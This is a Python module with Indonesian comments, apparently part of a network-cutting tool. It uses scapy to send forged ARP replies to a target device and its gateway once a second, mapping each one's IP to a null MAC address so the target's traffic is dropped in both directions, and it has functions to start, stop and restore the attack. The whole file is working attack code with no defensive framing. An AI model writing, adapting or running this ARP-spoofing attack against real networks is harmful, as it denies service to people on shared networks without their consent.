"""
Memutus jaringan target dengan ARP spoofing: kirim ARP reply palsu
agar target mengira gateway punya MAC yang salah (traffic hilang).
Pakai Ether(dst=target_mac) + sendp() supaya paket sampai ke target.
Butuh: Npcap, scapy, jalankan sebagai Administrator.
"""
import threading
import time
import warnings
from scapy.all import ARP, Ether, sendp

# Stop flag untuk thread
_cut_threads = {}


def _send_fake_arp(gateway_ip, gateway_mac, target_ip, target_mac, fake_mac, iface, stop_event):
    """
    Loop kirim ARP reply:
    1. Ke target: "Gateway = fake_mac" -> target kirim traffic ke nowhere
    2. Ke gateway: "Target IP = fake_mac" -> gateway kirim balasan ke nowhere (putus 2 arah)
    Pakai Ether(dst=...) + sendp() agar paket sampai ke NIC yang benar.
    """
    if not fake_mac or fake_mac == "(gateway)":
        fake_mac = "00:00:00:00:00:00"
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            while not stop_event.is_set():
                # Ke TARGET: gateway punya MAC palsu -> target tidak bisa kirim ke internet
                pkt_target = (
                    Ether(dst=target_mac)
                    / ARP(
                        op=2,
                        psrc=gateway_ip,
                        hwsrc=fake_mac,
                        pdst=target_ip,
                        hwdst=target_mac,
                    )
                )
                sendp(pkt_target, iface=iface, verbose=0)
                # Ke GATEWAY: target IP punya MAC palsu -> balasan dari internet tidak sampai ke target
                if gateway_mac and gateway_mac != "(gateway)":
                    pkt_gw = (
                        Ether(dst=gateway_mac)
                        / ARP(
                            op=2,
                            psrc=target_ip,
                            hwsrc=fake_mac,
                            pdst=gateway_ip,
                            hwdst=gateway_mac,
                        )
                    )
                    sendp(pkt_gw, iface=iface, verbose=0)
                time.sleep(1)
    except Exception:
        pass


def start_cut(gateway_ip, target_ip, target_mac, gateway_mac=None, iface=None):
    """
    Mulai putus jaringan untuk target_ip (dua arah jika gateway_mac ada).
    target_mac wajib dari hasil scan.
    Returns (True, None) atau (False, pesan_error).
    """
    global _cut_threads
    if not target_mac or target_mac == "(gateway)":
        return False, "MAC target tidak diketahui. Lakukan scan ulang."
    key = target_ip
    if key in _cut_threads:
        return False, "Target sudah dalam mode putus."

    stop_event = threading.Event()
    t = threading.Thread(
        target=_send_fake_arp,
        args=(gateway_ip, gateway_mac or "", target_ip, target_mac, "00:00:00:00:00:00", iface, stop_event),
        daemon=True,
    )
    _cut_threads[key] = (t, stop_event)
    t.start()
    return True, None


def stop_cut(target_ip):
    """Hentikan putus jaringan untuk target_ip."""
    global _cut_threads
    key = target_ip
    if key not in _cut_threads:
        return False, "Target tidak sedang di-putus."
    _, stop_event = _cut_threads[key]
    stop_event.set()
    del _cut_threads[key]
    return True, None


def restore_target(gateway_ip, gateway_mac, target_ip, target_mac, iface=None):
    """
    Pulihkan target: kirim ARP reply benar (gateway IP -> gateway MAC)
    dengan Ether(dst=target_mac) + sendp().
    """
    if not gateway_mac or gateway_mac == "(gateway)":
        stop_cut(target_ip)
        return True, None
    if not target_mac or target_mac == "(gateway)":
        stop_cut(target_ip)
        return True, None
    try:
        pkt = (
            Ether(dst=target_mac)
            / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac, pdst=target_ip, hwdst=target_mac)
        )
        for _ in range(3):
            sendp(pkt, iface=iface, verbose=0)
            time.sleep(0.2)
    except Exception as e:
        return False, str(e)
    stop_cut(target_ip)
    return True, None
